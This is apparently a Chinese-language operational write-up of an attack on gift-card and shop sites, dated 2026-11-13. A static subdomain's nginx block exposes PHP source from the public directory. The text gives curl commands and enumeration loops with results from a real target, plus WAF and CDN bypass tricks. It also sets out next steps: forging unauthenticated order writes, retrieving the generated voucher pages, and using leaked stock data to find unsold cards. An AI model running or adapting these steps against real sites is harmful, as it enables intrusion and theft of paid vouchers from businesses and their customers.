# 静态文件子域把站点 public 当纯静态根 → PHP 源码 + 前端导出数据全量匿名下载

## 0. 目标形态与前置
- 典型：发卡/礼品卡/商城站，后端 ThinkPHP；前端把静态资源挂在独立子域（`file.` / `static.` / `cdn.` / `img.`）。
- 缺陷根因：该子域 nginx server 块只有 `root <站点>/public;`，**没有** `location ~ \.php$ { fastcgi_pass ... }`，
  于是 public 下的每个 .php 都被当静态文件原样下发。
- 判断线索：主站 HTML/JS 里出现 `https://file.<主域>/assets/libs/...js`，说明该子域直接映射站点源码的 public 目录。
- 零凭据；浏览器 UA；前置 Cloudflare 不影响（CF 回源后由该 vhost 自行处理）。
- 频率：只读 GET，≤1 req/s，不要并发（静态目录爆破没必要，靠源码里的相对路径推导更省事）。

## 1. 主判据（一发定性）
```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0 Safari/537.36'
H=https://<STATIC_HOST>
curl -sk -A "$UA" "$H/assets/libs/trade/pay.php" -D pay.hdr -o pay.php -w '%{http_code} %{size_download}\n'
head -3 pay.hdr; head -5 pay.php
```
成立三条：
1. HTTP 200；
2. body 首行是 `<?php`（原文，不是执行结果、不是空白）；
3. 字节数与真实 PHP 文件同量级（本案 4503B）。

`Content-Type` 可能是 `application/octet-stream`，也可能是 `text/plain` —— **以 body 为准，不要只信头**。

## 2. 扩面：把 public 里能读的都读一遍
```bash
for p in \
  /assets/libs/trade/pay.php \
  /assets/libs/options/getDomainOptions.php \
  /assets/libs/trade/notify.php \
  /d/catalog.js \
  /d/data/catalog.json \
  /robots.txt ; do
  printf '%-48s ' "$p"
  curl -sk -A "$UA" -o /dev/null -w '%{http_code} %{size_download} %{content_type}\n' "$H$p"
  sleep 1
done
```
实测分布（本案）：
- `/assets/libs/trade/pay.php` → 200 / 4503B
- `/assets/libs/options/getDomainOptions.php` → 200 / 2025B
- `/d/catalog.js` → 200 / 181146B
- `/d/data/catalog.json` → 200 / 181120B
- `/uploads/20241130/*.jpg` → 200（图片直读）
- `/` → 403（548B nginx）、`/application/*` `/runtime/*` `/.env` → 404

上面这组"200 与 404/403 混杂"本身就是 root 指向 public 的指纹：
源码根（application/、runtime/、thinkphp/、.env）在 public 之上取不到，而 public 内一切可读。

## 3. 泄露内容与后续利用（本案实际拿到的）
`pay.php` 源码给出：
```php
require_once '../../../../thinkphp/base.php';
$config = include __DIR__ . '/../../../../application/database.php';   // 反推 webroot 层级
Db::name('fish')->insert([...]);                                        // 未鉴权订单写入逻辑
sendSuccessResponse("/epay/$order_number.php");                          // 订单凭证页 URL 生成规则
$order_page_path = __DIR__ . "/../../../epay/$order_number.php";         // 静态凭证页落盘位置
```
`getDomainOptions.php` 源码给出：
```php
// 读 options 表 name=domain，explode("\n") 返回域池（跳转域名池）
```
`/d/data/catalog.json` 与 `window.__CATALOG_DATA__` 同源，整份前端导出：商品列表、价格、
`goods_id`、`stock` 等（本案 290 件，含 1000 面值卡 stock=1180）。

可延伸的方向：
1. 源码里有 `__DIR__ . '/../../../xxx'` → 直接反推 webroot 与同级目录，避免目录爆破。
2. 若泄露的是订单写入脚本，可照源码构造未鉴权 POST 写单，再按 `sendSuccessResponse("/epay/<order_number>.php")`
   的命名规则取生成的静态凭证页 —— 兑换凭证页本身若也落在 public 外则取不到，落在 public 内则直读。
3. 若 `database.php` 恰在 public 内 → 直接拿数据库四元组；本例在其上，故 404。
4. catalog.json 的 stock 字段可用于挑"未售出/有库存"的商品，配合订单接口判断哪些凭证还没被买走。

## 4. 判据对照（防误报）
| 现象 | 结论 |
|-|-|
| 200 + body 首行 `<?php` + 正常字节数 | 成立 |
| 200 但 body 是 JSON / 空白 / HTML | PHP 正常解析，不成立 |
| 200 但 text/html 且体积极短（nginx 默认页/403 页） | 打到默认 vhost，需带正确 Host+SNI |
| 404 / 403 | 该子域 root 不在站点 public，或已修复 |
| 同子域静态资源 200、源码路径全 404 | 只有导出产物在 public，源码不在，改打 /d/ /uploads/ 面 |

## 5. 失败常见原因
1. 用了裸 curl UA 被 WAF 挡 → 换标准 Chrome UA。
2. 目标前置 CDN 且按路径回源，`/assets/` 被缓存成 404 → 加随机 query 或换回源 IP + `--resolve`。
3. 打的是对象存储桶域名（S3/OSS）→ 那类只返回对象，不存在源码泄露，别混。
4. 复现时拿到的是压缩/编码后的 JS，不是 .php → 说明该路径已改由前端构建产物接管，去 HTML 里找真实接口域名。

## 6. 本案证据（2026-11-13，finding_id=582）
- `curl -sS -k https://<STATIC_HOST>/assets/libs/trade/pay.php -w '%{http_code} %{size_download}'` → `200 4503`
- `.../assets/libs/options/getDomainOptions.php` → `200 2025`
- `.../d/data/catalog.json` → `200 181120`
- 全程无任何凭据；两次请求均 200 且首行为 `<?php`。